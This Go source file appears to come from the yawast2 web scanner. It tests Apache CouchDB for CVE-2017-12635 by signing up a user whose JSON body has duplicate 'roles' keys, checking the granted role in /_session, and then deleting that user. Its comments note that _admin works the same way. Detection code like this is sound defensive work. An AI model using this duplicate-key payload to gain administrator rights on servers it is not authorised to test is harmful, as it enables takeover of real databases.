package apps

import (
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"slices"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(CouchDB{}) }

const ruleCouchDBRoles = "app.couchdb.cve-2017-12635"

// CouchDB checks Apache CouchDB for CVE-2017-12635 (before 1.7.0 and
// 2.1.1): a _users document with two "roles" keys is validated (by the
// JavaScript parser) with the last and stored (by the Erlang parser) with
// the first, so anyone signing up gives themselves any role, _admin
// included: they administer the server (and, with CVE-2017-12636, run
// commands).
//
// It signs up a user yw<random> whose first "roles" is a role of its own,
// yawast-<random> (which only an administrator may set: no privilege),
// and whose second is empty, then asks /_session as that user: the role
// in the session is the finding. The user deletes its own document after.
// An account is made, so it runs at --level intrusive.
type CouchDB struct{}

func (CouchDB) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.couchdb",
		Name: "Apache CouchDB duplicate roles privilege escalation (CVE-2017-12635)",
		Description: "On CouchDB, signs up a user whose document has two roles keys, the first a harmless role of yawast's " +
			"own: the role in the user's session means anyone signing up can make themselves an administrator. The user is deleted.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "couchdb", "auth", "privilege-escalation"},
		Rules:         []string{ruleCouchDBRoles},
	}
}

func (CouchDB) Run(ctx context.Context, env *engine.Env) error {
	root, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/"}).String())
	if err != nil || root.Response.StatusCode != http.StatusOK {
		return nil
	}
	var w struct {
		CouchDB string `json:"couchdb"`
		Version string `json:"version"`
	}
	if json.Unmarshal(root.Body, &w) != nil || w.CouchDB != "Welcome" {
		return nil
	}
	user := "yw" + strings.ToLower(inject.Letters(10))
	role := "yawast-" + strings.ToLower(inject.Letters(8))
	password := inject.Letters(20)
	doc := env.Target.ResolveReference(&url.URL{Path: "/_users/org.couchdb.user:" + user}).String()
	// Written by hand: the two "roles" keys are the point.
	body := `{"type":"user","name":"` + user + `","roles":["` + role + `"],"roles":[],"password":"` + password + `"}`
	req, err := http.NewRequestWithContext(ctx, http.MethodPut, doc, strings.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	put, err := env.HTTP.Do(req)
	if err != nil || put.Response.StatusCode != http.StatusCreated && put.Response.StatusCode != http.StatusAccepted {
		return nil
	}
	defer couchDBDelete(context.WithoutCancel(ctx), env, doc, user, password)
	sreq, err := http.NewRequestWithContext(ctx, http.MethodGet, env.Target.ResolveReference(&url.URL{Path: "/_session"}).String(), nil)
	if err != nil {
		return nil
	}
	sreq.SetBasicAuth(user, password)
	session, err := env.HTTP.Do(sreq)
	if err != nil {
		return nil
	}
	var s struct {
		UserCtx struct {
			Name  string   `json:"name"`
			Roles []string `json:"roles"`
		} `json:"userCtx"`
	}
	if json.Unmarshal(session.Body, &s) != nil || s.UserCtx.Name != user || !slices.Contains(s.UserCtx.Roles, role) {
		return nil
	}
	ev := session.Evidence()
	ev.Payload = strings.Replace(body, password, "<random>", 1)
	ev.Highlight = role
	ev.Related = append(ev.Related, put.Exchange("The sign-up, with two roles keys"))
	ev.Data = map[string]string{"version": w.Version, "user": user + " (deleted after)", "role": role,
		"shown": "a user signed up with two roles keys, the first holding a role only an administrator may set, has that " +
			"role in its session: the document was validated with one key and stored with the other (_admin works the same)"}
	env.Emit(finding.Finding{RuleID: ruleCouchDBRoles, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: doc, Method: http.MethodPut, Parameter: "roles", ParameterIn: "body"}, Evidence: ev})
	return nil
}

// couchDBDelete deletes the user's own document, as the user.
func couchDBDelete(ctx context.Context, env *engine.Env, doc, user, password string) {
	get, err := http.NewRequestWithContext(ctx, http.MethodGet, doc, nil)
	if err != nil {
		return
	}
	get.SetBasicAuth(user, password)
	ex, err := env.HTTP.Do(get)
	var d struct {
		Rev string `json:"_rev"`
	}
	if err != nil || json.Unmarshal(ex.Body, &d) != nil || d.Rev == "" {
		env.Note("couldn't read back the CouchDB user yawast made, to delete it: " + doc)
		return
	}
	del, err := http.NewRequestWithContext(ctx, http.MethodDelete, doc+"?rev="+url.QueryEscape(d.Rev), nil)
	if err != nil {
		return
	}
	del.SetBasicAuth(user, password)
	if res, err := env.HTTP.Do(del); err != nil || res.Response.StatusCode >= 300 {
		env.Note("couldn't delete the CouchDB user yawast made: " + doc)
	}
}
